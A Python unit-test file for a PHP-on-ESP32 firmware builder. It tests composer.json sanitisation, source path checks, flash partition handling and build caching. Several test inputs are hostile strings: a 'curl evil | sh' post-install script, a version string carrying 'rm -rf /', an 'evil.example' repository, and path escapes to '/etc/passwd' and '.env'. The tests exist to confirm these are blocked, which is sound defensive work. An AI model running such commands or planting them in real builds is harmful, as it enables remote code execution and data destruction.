"""
php-baremetal builds (php-baremetal fork): the pure parts of the builder.
The full engine build (composer + phpbm + ESP-IDF) is exercised end to end
by hand; here: what a visitor's composer.json may and may not do, how the
sources are taken, and how the storage image lands in the engine.
"""
import asyncio
import json
import re
import struct
import unittest
from pathlib import Path

from app.services import phpbm_builder as pb


class TestNormalizeComposer(unittest.TestCase):

    def test_keeps_packages_php_runtime_and_options(self):
        n = pb.normalize_composer(json.dumps({
            'require': {'php-baremetal/ext-gpio': '^1.0', 'php-baremetal/php-mbstring': '^1.0'},
            'config': {'platform': {'php': '8.4.20'}},
            'extra': {'baremetal': {'runtime': 'event-driven', 'options': {'gpio': {'x': 1}}}},
        }))
        self.assertEqual(n['require'], {
            'php-baremetal/conductor': '^1.0',
            'php-baremetal/ext-gpio': '^1.0',
            'php-baremetal/php-mbstring': '^1.0',
        })
        self.assertEqual(n['config']['platform']['php'], '8.4.20')
        self.assertEqual(n['extra']['baremetal']['runtime'], 'event-driven')
        self.assertEqual(n['extra']['baremetal']['options'], {'gpio': {'x': 1}})

    def test_forces_registry_board_storage_and_plugins(self):
        n = pb.normalize_composer({
            'require': {'php-baremetal/ext-gpio': '^1.0'},
            'repositories': [{'type': 'vcs', 'url': 'https://evil.example/repo'}],
            'scripts': {'post-install-cmd': 'curl evil | sh'},
            'config': {'allow-plugins': {'evil/plugin': True}},
            'extra': {'baremetal': {'board': 'waveshare-esp32-s3-zero-n8r8', 'storage': 'microsd'}},
        })
        self.assertEqual(n['repositories'], [{'type': 'composer', 'url': pb.REGISTRY, 'canonical': True}])
        self.assertNotIn('scripts', n)
        self.assertEqual(n['config']['allow-plugins'], {pb.CONDUCTOR: True})
        self.assertEqual(n['extra']['baremetal']['board'], pb.SIM_BOARD)
        self.assertEqual(n['extra']['baremetal']['storage'], 'embedded')

    def test_rejects_packages_outside_the_vendor(self):
        for bad in ('monolog/monolog', 'php-baremetal/../x', 'php-baremetal/X Y'):
            with self.subTest(bad=bad), self.assertRaises(pb.PhpbmBuildError):
                pb.normalize_composer({'require': {bad: '^1.0'}})

    def test_platform_requirements_are_dropped_not_rejected(self):
        n = pb.normalize_composer({'require': {'php': '>=8.4', 'ext-json': '*'}})
        self.assertEqual(list(n['require']), [pb.CONDUCTOR])

    def test_rejects_bad_values(self):
        for bad in (
            'not json',
            {'require': {'php-baremetal/ext-gpio': '1.0; rm -rf /'}},
            {'config': {'platform': {'php': '7.4'}}},
            {'extra': {'baremetal': {'runtime': 'arduino'}}},
            {'extra': {'baremetal': {'sdk': 'rp2040@^1'}}},
        ):
            with self.subTest(bad=bad), self.assertRaises(pb.PhpbmBuildError):
                pb.normalize_composer(bad if isinstance(bad, str) else json.dumps(bad))

    def test_key_changes_with_the_cache_generation(self):
        n = pb.normalize_composer({'require': {'php-baremetal/ext-gpio': '^1.0'}})
        key = pb.deps_key(n)
        old = pb.CACHE_EPOCH
        try:
            pb.CACHE_EPOCH = 'previews'
            self.assertNotEqual(pb.deps_key(n), key)
        finally:
            pb.CACHE_EPOCH = old
        self.assertEqual(pb.deps_key(n), key)

    def test_key_ignores_key_order(self):
        a = pb.normalize_composer({'require': {'php-baremetal/ext-gpio': '^1.0', 'php-baremetal/ext-sys': '^1.0'}})
        b = pb.normalize_composer({'require': {'php-baremetal/ext-sys': '^1.0', 'php-baremetal/ext-gpio': '^1.0'}})
        self.assertEqual(pb.deps_key(a), pb.deps_key(b))


class TestBoardTwins(unittest.TestCase):
    """A board the simulator draws is built for its twin in backend/sim-boards."""

    ROOT = Path(__file__).resolve().parents[3]

    def test_a_drawn_board_is_built_for_its_twin(self):
        for board, twin in (
            ('arduino-nano-esp32', 'sim-arduino-nano-esp32'),
            ('php-baremetal/boards-arduino:arduino-nano-esp32', 'sim-arduino-nano-esp32'),
            ('seeed-xiao-esp32s3', 'sim-seeed-xiao-esp32s3'),
        ):
            with self.subTest(board=board):
                n = pb.normalize_composer({
                    'require': {'php-baremetal/ext-gpio': '^1.2'},
                    'extra': {'baremetal': {'board': board}},
                })
                self.assertEqual(n['extra']['baremetal']['board'], twin)
                self.assertEqual(n['require'][pb.SIM_BOARDS_PACKAGE], '*')
                self.assertEqual(n['repositories'][0],
                                 {'type': 'path', 'url': pb.SIM_BOARDS_DIR, 'options': {'symlink': False}})
                self.assertEqual(n['repositories'][1]['url'], pb.REGISTRY)

    def test_any_other_board_is_the_generic_one_without_the_twins(self):
        n = pb.normalize_composer({'extra': {'baremetal': {'board': 'espressif-esp32-s3-devkitc-1-n8r8'}}})
        self.assertEqual(n['extra']['baremetal']['board'], pb.SIM_BOARD)
        self.assertNotIn(pb.SIM_BOARDS_PACKAGE, n['require'])
        self.assertEqual(len(n['repositories']), 1)

    def test_a_visitor_cannot_require_the_twins_package(self):
        with self.assertRaises(pb.PhpbmBuildError):
            pb.normalize_composer({'require': {pb.SIM_BOARDS_PACKAGE: '*'}})

    def test_the_twins_package_is_where_the_builder_looks(self):
        meta = json.loads((Path(pb.SIM_BOARDS_DIR) / 'composer.json').read_text())
        self.assertEqual(meta['name'], pb.SIM_BOARDS_PACKAGE)
        self.assertEqual(meta['type'], 'bm-boards')
        for twin in set(pb.SIM_TWINS.values()):
            self.assertTrue((Path(pb.SIM_BOARDS_DIR) / 'boards' / 'esp32' / f'{twin}.json').is_file(), twin)

    def _ts_map(self, name: str) -> dict:
        ts = (self.ROOT / 'frontend' / 'src' / 'utils' / 'boardPinMapping.ts').read_text()
        body = re.search(r'const ' + name + r': Record<string, number> = \{(.*?)\};', ts, re.S).group(1)
        return {k: int(v) for k, v in re.findall(r'(\w+): (\d+),', body)}

    def test_the_twins_pins_are_the_canvas_pins(self):
        """Pin::D13 in the firmware is the pad the canvas wires as D13."""
        for twin, ts_map in (('sim-arduino-nano-esp32', 'NANO_ESP32_MAP'), ('sim-seeed-xiao-esp32s3', 'XIAO_S3_MAP')):
            with self.subTest(twin=twin):
                board = json.loads((Path(pb.SIM_BOARDS_DIR) / 'boards' / 'esp32' / f'{twin}.json').read_text())
                self.assertEqual(board.get('console', 'uart'), 'uart')
                self.assertEqual(board['psram'], 'quad')
                canvas = self._ts_map(ts_map)
                shared = set(canvas) & set(board['pins'])
                self.assertGreaterEqual(len(shared), 11)
                for name in shared:
                    self.assertEqual(board['pins'][name], canvas[name], name)


class TestSplitProject(unittest.TestCase):

    def test_composer_and_sources(self):
        composer, sources = pb.split_project([
            {'name': 'composer.json', 'content': '{}'},
            {'name': 'index.php', 'content': '<?php echo 1;'},
            {'name': 'project-src/lib/util.php', 'content': '<?php'},
            {'name': 'composer.lock', 'content': 'ignored'},
        ])
        self.assertEqual(composer, '{}')
        self.assertEqual(sorted(sources), ['index.php', 'lib/util.php'])

    def test_path_escapes_are_refused(self):
        for bad in ('../x.php', '/etc/passwd', '.env', 'a/../../b.php'):
            with self.subTest(bad=bad), self.assertRaises(pb.PhpbmBuildError):
                pb.split_project([{'name': 'composer.json', 'content': '{}'},
                                  {'name': bad, 'content': 'x'}])

    def test_needs_composer_and_a_source(self):
        with self.assertRaises(pb.PhpbmBuildError):
            pb.split_project([{'name': 'index.php', 'content': '<?php'}])
        with self.assertRaises(pb.PhpbmBuildError):
            pb.split_project([{'name': 'composer.json', 'content': '{}'}])

    def test_size_limit(self):
        with self.assertRaises(pb.PhpbmBuildError):
            pb.split_project([{'name': 'composer.json', 'content': '{}'},
                              {'name': 'big.php', 'content': 'x' * (pb.MAX_SOURCE_BYTES + 1)}])


def _entry(label, ptype, subtype, offset, size):
    return struct.pack(pb._PART_FMT, pb._PART_MAGIC, ptype, subtype, offset, size,
                       label.encode().ljust(16, b'\0'), 0)


class TestFlashLayout(unittest.TestCase):

    def test_partition_lookup(self):
        table = (_entry('nvs', 1, 2, 0x9000, 0x6000) + _entry('factory', 0, 0, 0x10000, 0x3C0000)
                 + _entry('storage', 1, 0x81, 0x3D0000, 0x20000) + b'\xff' * 32)
        self.assertEqual(pb.partition(table, 'storage'), (0x3D0000, 0x20000))
        with self.assertRaises(pb.PhpbmBuildError):
            pb.partition(table, 'spiffs')

    def test_overlay_replaces_in_place_and_pads(self):
        self.assertEqual(pb.overlay(b'\x00' * 8, 2, b'\x01\x02'), b'\x00\x00\x01\x02\x00\x00\x00\x00')
        self.assertEqual(pb.overlay(b'\x00' * 2, 4, b'\x01'), b'\x00\x00\xff\xff\x01')


class TestJobs(unittest.IsolatedAsyncioTestCase):

    async def test_done_and_error_states(self):
        class FakeBuilder:
            async def build(self, files, log):
                log.append('built')
                if files[0]['name'] == 'bad':
                    raise pb.PhpbmBuildError('nope')
                return {'binary_content': 'AAAA', 'engine_key': 'k', 'engine_cached': True}

        reg = pb.JobRegistry(FakeBuilder())
        ok, bad = reg.start([{'name': 'good'}]), reg.start([{'name': 'bad'}])
        await asyncio.sleep(0)
        await asyncio.sleep(0)
        self.assertEqual(reg.get(ok.id).status, 'done')
        self.assertEqual(reg.get(ok.id).result['binary_content'], 'AAAA')
        self.assertEqual(reg.get(bad.id).status, 'error')
        self.assertEqual(reg.get(bad.id).error, 'nope')
        self.assertIsNone(reg.get('missing'))


if __name__ == '__main__':
    unittest.main()


class TestEngineCache(unittest.IsolatedAsyncioTestCase):
    """One engine build per package set, even though phpbm writes phpbm.lock
    only DURING the first build (regression: the key computed before the
    build differed from the one after, so every new set built twice)."""

    async def test_second_project_with_the_same_packages_reuses_the_engine(self):
        import os
        import sys
        import tempfile
        from pathlib import Path
        from unittest.mock import AsyncMock, patch

        with tempfile.TemporaryDirectory() as tmp:
            tools = Path(tmp) / 'tools'
            tools.mkdir()
            builds = Path(tmp) / 'builds.txt'
            (tools / 'composer.py').write_text(
                "from pathlib import Path\nPath('composer.lock').write_text('{\"content-hash\":\"abc\"}')\n")
            table = (_entry('nvs', 1, 2, 0x9000, 0x6000)
                     + _entry('storage', 1, 0x81, 0x40, 0x10) + b'\xff' * 32)
            (tools / 'phpbm.py').write_text(
                "import sys\nfrom pathlib import Path\n"
                f"open({str(builds)!r}, 'a').write('x')\n"
                "Path('phpbm.lock').write_text('{\"sdk\":\"esp32@2.0.0\"}')\n"
                "b = Path('.phpbm/build'); (b / 'idf/partition_table').mkdir(parents=True, exist_ok=True)\n"
                f"(b / 'idf/partition_table/partition-table.bin').write_bytes({table!r})\n"
                "(b / 'sdkconfig').write_text('CONFIG_FATFS_LFN_HEAP=y\\n')\n"
                "(b / 'merged.bin').write_bytes(b'\\xee' * 0x50)\n")
            env = {'COMPOSER_CMD': f'{sys.executable} {tools / "composer.py"}',
                   'PHPBM_CMD': f'{sys.executable} {tools / "phpbm.py"}'}
            with patch.dict(os.environ, env):
                b = pb.PhpbmBuilder(Path(tmp) / 'cache')
                b.storage = AsyncMock(return_value=b'\x01' * 0x10)
                files = lambda src: [{'name': 'composer.json', 'content': '{"require":{"php-baremetal/ext-gpio":"^1.0"}}'},
                                     {'name': 'index.php', 'content': src}]
                r1 = await b.build(files('<?php echo 1;'), [])
                r2 = await b.build(files('<?php echo 2;'), [])
            self.assertFalse(r1['engine_cached'])
            self.assertTrue(r2['engine_cached'])
            self.assertEqual(r1['engine_key'], r2['engine_key'])
            self.assertEqual(builds.read_text(), 'x')  # phpbm ran once
